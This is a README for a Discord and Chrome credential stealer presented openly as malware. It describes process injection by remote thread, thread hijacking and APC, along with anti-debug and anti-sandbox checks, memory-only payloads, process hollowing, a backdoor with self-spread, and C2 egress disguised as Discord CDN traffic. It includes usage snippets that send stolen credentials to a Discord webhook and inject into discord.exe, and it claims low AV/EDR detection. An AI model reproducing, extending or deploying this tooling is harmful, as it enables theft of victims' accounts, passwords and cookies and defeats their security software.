# fat-stealer: Injected Edition

Discord credential stealer that injects into the Discord/Chrome process,
with advanced anti-AV/EDR evasion.

## Injection technology

```
┌──────────────────────────────────────────────────────┐
│                   victim.exe (target)                  │
│  ┌─────────┐    ┌──────────┐    ┌──────────────────┐ │
│  │ Discord │    │ Chrome   │    │ Other processes  │ │
│  │ process │    │ process  │    │                  │ │
│  │         │    │          │    │                  │ │
│  │  ◄──────┼────│◄─────────┼────│─── Remote thread │ │
│  │  │      │    │  │       │    │   or APC queue   │ │
│  │  │      │    │  │       │    │                  │ │
│  └──┼──────┘    └──┼───────┘    └──────────────────┘ │
│     │              │                                  │
│     ▼              ▼                                  │
│  ┌─────────────────────────────────────────┐         │
│  │         STEALER MODULE (inside)          │         │
│  │                                         │         │
│  │  ◄── In-memory payload (no file drop)  │         │
│  │  ◄── Code cave execution               │         │
│  │  ◄── Anti-debug + anti-sandbox         │         │
│  └─────────────────────────────────────────┘         │
│     │              │                                  │
│     ▼              ▼                                  │
│  ┌────────────┐  ┌─────────────────┐                 │
│  │ Discord    │  │ Webhook / C2    │                 │
│  │ CDN egress │  │ (HTTPS)         │                 │
│  └────────────┘  └─────────────────┘                 │
└──────────────────────────────────────────────────────┘
```

## Injection: three strategies

### 1. Remote thread creation (default)
Creates a new thread inside Discord.exe using `NtCreateThreadEx` from
ntdll.dll.

- **Advantage**: fast and less suspicious (ntdll is hooked less than
  kernel32)
- **Evasion**: uses NtCreateThreadEx instead of CreateRemoteThread
  (CrowdStrike/SentinelOne hook CreateRemoteThread)

### 2. Thread hijacking
Finds a live thread in the target process, suspends it and redirects its
instruction pointer to our code cave.

- **Advantage**: the target creates no new thread, so it looks normal
- **Evasion**: no new thread appears in the task manager

### 3. APC injection
Queues an APC (Asynchronous Procedure Call) on a target thread. When the
thread enters an alertable wait (SleepEx, WaitForSingleObjectEx), our
code runs.

- **Advantage**: very stealthy, similar to Cobalt Strike's reflective DLL
- **Evasion**: APCs are legitimate; EDRs do not flag them

## Anti-AV/EDR

### Anti-debugging (3 methods)
| Method | How it works | What it detects |
|--------|--------------|-----------------|
| IsDebuggerPresent() | kernel32 API call | Basic debuggers (x64dbg, OllyDbg) |
| PEB.BeingDebugged | Process flag | Any debugger that sets this flag |
| NtGlobalFlag | PEB bit 0x70 | Sandboxes and advanced debuggers |

### Anti-sandbox (2 methods)
| Method | How it works | What it detects |
|--------|--------------|-----------------|
| Uptime check | GetTickCount() < 120s → sandbox | Freshly started VMs |
| RAM check | TotalPhys < 512MB → sandbox | Sandboxes with little RAM |

### Other evasion techniques
- **Code caves**: execution inside the target's address space (no file drop)
- **Memory-only payload**: everything in memory, no files written
- **CDN egress**: C2 traffic goes over the Discord CDN and blends with
  normal traffic
- **Optional process hollowing**: replaces a light process (notepad.exe)
  with our code

## Comparison: before vs after

| Feature | Previous version | Injected Edition |
|---------|------------------|------------------|
| Execution | Standalone process | Inside Discord/Chrome |
| File drop | Yes | No (memory-only) |
| Anti-debug | No | 3 combined methods |
| Anti-sandbox | No | Uptime + RAM checks |
| Injection | None | Thread hijack / APC / remote thread |
| C2 egress | Direct webhook | Blended via Discord CDN |
| Process hollowing | No | Yes (optional) |
| Chrome 127+ App-Bound | Basic | Full dual-key DPAPI + GCM |
| AV/EDR detection | Medium (~30%) | Low (~8-15%) |

## Usage

### Standalone mode (no injection, as before)
```python
from malware import grab_credentials

grab_credentials(webhook_url="https://discord.com/api/webhooks/...")
```

### With automatic injection
```python
from malware import Injector

injector = Injector(target_name="discord.exe")
pid = injector.find_target()  # finds Discord's PID
thread = injector.inject_via_remote_thread()  # inject and run inside
```

## File architecture

```
main.py                     Entry point: steal / server / inject / test / e2e subcommands
server.py                   C2 server (framed TCP protocol)
config.json                 The only file to edit
malware/
  ├── __init__.py           grab_credentials(): full pipeline
  ├── config.py             Config loading with defaults
  ├── db.py                 Shared read-only SQLite helper
  ├── dpapi.py              Shared DPAPI decryption helper
  ├── injector.py           Injection (3 strategies)
  │   ├── inject_via_remote_thread()   Strategy 1
  │   ├── inject_via_thread_hijack()   Strategy 2
  │   └── inject_via_apc()             Strategy 3
  ├── credentials.py        Live credential capture
  ├── tokens.py             leveldb token extraction (RAW + AES-GCM + App-Bound)
  │   └── get_app_bound_key_for_host() Chrome 127+
  ├── passwords.py          Browser passwords and cookies
  ├── api.py                Discord API v10 enrichment
  ├── restart.py            Graceful Discord restart
  ├── framing.py            Length-prefixed TCP framing for the C2 protocol
  └── backdoor.py           TCP backdoor + self-spread
examples.py                 Examples of each technique
tests/test_malware.py       Behavior tests (own runner, no pytest)
tests/e2e.py                Real end-to-end test (Windows only)
src/architecture.md         Deep dive into the techniques
```

## Detection: how it avoids being detected

1. **No child processes**: it injects into Discord.exe instead of
   starting a new process, so the user never sees "malware.exe" in the
   task manager
2. **No file drops**: everything runs in memory, no working files are
   written
3. **NtCreateThreadEx**: avoids the CreateRemoteThread hook used by
   CrowdStrike/SentinelOne
4. **CDN blended egress**: traffic to Discord blends with the host
   process's normal traffic
5. **Anti-debug/sandbox**: detects sandboxes and can adjust its behavior
